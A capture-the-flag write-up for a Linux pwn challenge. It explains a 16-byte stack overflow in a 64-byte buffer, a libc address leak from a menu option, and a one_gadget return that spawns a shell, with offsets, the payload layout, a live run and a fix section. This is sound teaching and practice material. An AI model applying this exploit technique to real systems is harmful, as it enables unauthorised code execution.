# Whispering Gallery v1.1 — Write-up
- **Flag:** BlackHatIndia{0n3_g4dg3t_wh1sp3r_bbd7574b}

- **Category:** Pwn / Linux userland (stack buffer overflow → libc leak → one_gadget)
- **Target:** nc 212.2.248.41 32048 — or ncat --ssl l-9a48df89a6874816-8080.cb917a97.tb7.in 443
- **Binary:** chall (x86-64, non-PIE, no stack canary, Partial RELRO)
- **libc:** Ubuntu GLIBC 2.31-0ubuntu9.17 (supplied by the service)

The dome amplifies whispers and politely repeats back one of the voices it has heard. The confession slot is narrow: after your words there is barely room for a single extra word before the dome stops listening.

That description is the whole exploit in prose: one overflowable buffer with room for exactly one extra 8-byte word past it (the saved return address), and a menu option that "repeats back a voice it has heard" — a libc address leak.

## 1. Recon
The advertised SSL endpoint on port 443 is just an HTTP reverse proxy (it answers raw TLS with 400 Bad Request). The challenge speaks plain TCP on the fallback 212.2.248.41:32048:

== Whispering Gallery v1.1 ==
1) whisper into the dome
2) hear the echo (libc voice)
3) download gallery plans (base64)
4) download the acoustics (libc, base64)
5) leave
>
Options 3 and 4 hand you the binary and the exact libc, base64-encoded between -----BEGIN BASE64----- / -----END BASE64----- markers. (Read until the END marker — the libc is ~2 MB and a naive time-boxed read truncates it.)

readelf on chall:

Type: EXEC → non-PIE, fixed addresses at 0x400000.
No __stack_chk_fail import → no canary.
Imports include read, printf, fgets, puts, dlopen, dlsym — but no system and no gets.
Interesting functions: whisper, echo, main, b64_dump.
## 2. The two primitives
echo (menu option 2) — the libc leak
dlopen(NULL, RTLD_NOW)          ; handle to the global symbol table
dlsym(handle, "puts")           ; resolve the *runtime* address of puts
printf("the dome echoes: %p", addr)
So option 2 prints the live address of puts in libc — the "libc voice". With the supplied libc, puts is at offset 0x84420, so:

libc_base = leaked_puts - 0x84420
whisper (menu option 1) — the overflow
char buf[0x40];                 // buffer at rbp-0x40  (64 bytes)
puts("the dome listens...");
printf("whisper> ");
read(0, buf, 0x50);             // reads up to 0x50 = 80 bytes  <-- bug
puts("[the dome hums]");
The buffer is 64 bytes but read accepts 80. The 16-byte overflow lands exactly:

bytes	target
0–63	buf[64]
64–71	saved RBP
72–79	return address
whisper ends in leave; ret, so we control the saved RBP (8 bytes) and the return address (8 bytes) — and nothing beyond it. That is the "single extra word": enough to redirect execution exactly once, with no room for a ROP chain on the stack (and no stack/PIE leak to pivot with).

## 3. One word of control → one_gadget
No system in the PLT, no room for a chain, no way to control argument registers directly. The intended finish for "one controlled return word + a libc leak + no canary" is a one_gadget: a single libc address that calls execve("/bin/sh", ...) when certain registers/stack slots are NULL.

For glibc 2.31-0ubuntu9.17 the one_gadgets sit together near execve, where /bin/sh is loaded into rdi right before the call:

0xe3afe:  mov rdx, r12
0xe3b01:  mov rsi, r15
0xe3b04:  lea rdi, [rip + 0x...]     ; rdi = "/bin/sh"
0xe3b0b:  call execve
giving three candidates:

gadget	effect	constraints
0xe3afe	execve("/bin/sh", r15, r12)	r15==NULL || [r15]==NULL; r12==NULL || [r12]==NULL
0xe3b01	execve("/bin/sh", r15, rdx)	r15==NULL || [r15]==NULL; rdx==NULL || [rdx]==NULL
0xe3b04	execve("/bin/sh", rsi, rdx)	rsi==NULL || [rsi]==NULL; rdx==NULL || [rdx]==NULL
We can't set registers, so we just try each against the live register state left by whisper's final puts. 0xe3b01 is the one that fires here — a shell as ctf.

## 4. Exploit
1. opt 2  -> parse "the dome echoes: 0x...."  -> libc_base = leak - 0x84420
2. opt 1  -> wait for "whisper> "
3. send exactly 80 bytes:  'A'*64 + p64(fake_rbp) + p64(libc_base + 0xe3b01)
4. whisper returns into the one_gadget -> execve("/bin/sh")
5. cat /app/.echo_card
Live run:

the dome echoes: 0x7fc9250a2420
[*] libc = 0x7fc92501e000
[*] OG   = libc + 0xe3b01
[the dome hums]
uid=1001(ctf) gid=1001(ctf) groups=1001(ctf)
BlackHatIndia{0n3_g4dg3t_wh1sp3r_bbd7574b}
## 5. Tooling note
The solving box was Windows with no Python/pwntools and only 32-bit MinGW binutils (which cannot disassemble x86-64), so the entire workflow ran on Node.js:

raw TCP sockets (net module) for service interaction and payload delivery;
a small hand-written ELF64 parser for libc symbols, /bin/sh, and the version string;
capstone-wasm for disassembly, plus a byte-scan for 48 8d 3d (lea rdi,[rip+x]) pointing at /bin/sh to locate the one_gadget region precisely.
## 6. Root cause & fix
read(0, buf, 0x50) into a char buf[0x40] — the length argument doesn't match the buffer. Read at most sizeof(buf) (and ideally sizeof(buf)-1). Compiling with a stack canary (-fstack-protector-strong) and PIE would also have blocked single-word return-address control and the fixed-address assumptions.
